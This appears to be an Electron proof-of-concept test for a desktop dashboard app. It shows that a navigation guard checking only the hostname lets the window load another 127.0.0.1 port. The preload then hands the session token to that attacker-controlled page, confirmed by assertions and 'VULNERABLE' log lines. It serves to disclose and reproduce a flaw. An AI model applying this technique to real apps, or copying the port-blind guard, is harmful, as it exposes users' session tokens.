const assert = require('node:assert/strict');
const http = require('node:http');
const { app, BrowserWindow, ipcMain, shell } = require('electron');

const TOKEN = 'CI_SYNTHETIC_SESSION_TOKEN_DO_NOT_USE';
const TOKEN_KEY = 'freellmapi_dashboard_token';

function listen(server) {
  return new Promise((resolve, reject) => {
    server.once('error', reject);
    server.listen(0, '127.0.0.1', () => resolve(server.address().port));
  });
}

async function main() {
  let trustedServer;
  let attackerServer;
  let win;
  try {
    await app.whenReady();
    ipcMain.handle('freeapi:session-token', () => TOKEN);

    trustedServer = http.createServer((_req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><title>trusted dashboard test</title><p>trusted</p>');
    });
    attackerServer = http.createServer((_req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><title>untrusted loopback page</title><p>attacker-controlled page</p>');
    });

    const trustedPort = await listen(trustedServer);
    const attackerPort = await listen(attackerServer);
    const trustedOrigin = `http://127.0.0.1:${trustedPort}`;
    const attackerUrl = `http://127.0.0.1:${attackerPort}/collect`;

    // Mirrors desktop/src/main.ts: only the hostname is checked, not the port.
    const isExternal = (url) => {
      try {
        const u = new URL(url);
        return (u.protocol === 'http:' || u.protocol === 'https:') && u.hostname !== '127.0.0.1';
      } catch {
        return false;
      }
    };

    const openedExternally = [];
    const originalOpenExternal = shell.openExternal;
    shell.openExternal = async (url) => { openedExternally.push(url); };

    win = new BrowserWindow({
      show: false,
      webPreferences: {
        preload: process.env.PRELOAD_PATH,
        contextIsolation: true,
        sandbox: false,
        nodeIntegration: false,
        additionalArguments: [`--freeapi-token=${TOKEN}`],
      },
    });

    win.webContents.on('will-navigate', (event, url) => {
      if (isExternal(url)) {
        event.preventDefault();
        void shell.openExternal(url);
      }
    });

    await win.loadURL(trustedOrigin);
    assert.equal(new URL(win.webContents.getURL()).origin, trustedOrigin);

    const loaded = new Promise((resolve, reject) => {
      const timeout = setTimeout(() => reject(new Error('timed out waiting for loopback navigation')), 15000);
      win.webContents.once('did-finish-load', () => { clearTimeout(timeout); resolve(); });
      win.webContents.once('did-fail-load', (_event, code, description) => {
        clearTimeout(timeout);
        reject(new Error(`navigation failed: ${code} ${description}`));
      });
    });

    // Simulate a dashboard navigation to a different service on 127.0.0.1.
    await win.webContents.executeJavaScript(`location.href = ${JSON.stringify(attackerUrl)}`);
    await loaded;

    const observed = await win.webContents.executeJavaScript(`(async () => ({
      origin: location.origin,
      storedToken: localStorage.getItem(${JSON.stringify(TOKEN_KEY)}),
      bridgeToken: await window.__FREEAPI_SESSION__(),
      desktopFlag: window.__FREEAPI_DESKTOP__
    }))()`);

    assert.equal(observed.origin, `http://127.0.0.1:${attackerPort}`);
    assert.equal(observed.storedToken, TOKEN, 'preload should seed the token into the new origin');
    assert.equal(observed.bridgeToken, TOKEN, 'preload bridge should return the session token on the new origin');
    assert.equal(observed.desktopFlag, true);
    assert.deepEqual(openedExternally, [], 'the current guard should not externalize a different loopback port');

    console.log('VULNERABLE: cross-port loopback navigation was allowed.');
    console.log('CONFIRMED: the real desktop preload seeded the session token on the attacker-controlled origin.');
    console.log('CONFIRMED: the exposed session bridge returned the synthetic session token.');
    console.log(`trusted origin: ${trustedOrigin}`);
    console.log(`attacker origin: http://127.0.0.1:${attackerPort}`);
    shell.openExternal = originalOpenExternal;
  } finally {
    if (win && !win.isDestroyed()) win.destroy();
    if (trustedServer?.listening) await new Promise(resolve => trustedServer.close(resolve));
    if (attackerServer?.listening) await new Promise(resolve => attackerServer.close(resolve));
    app.quit();
  }
}

main().catch((error) => {
  console.error(error);
  app.exit(1);
});
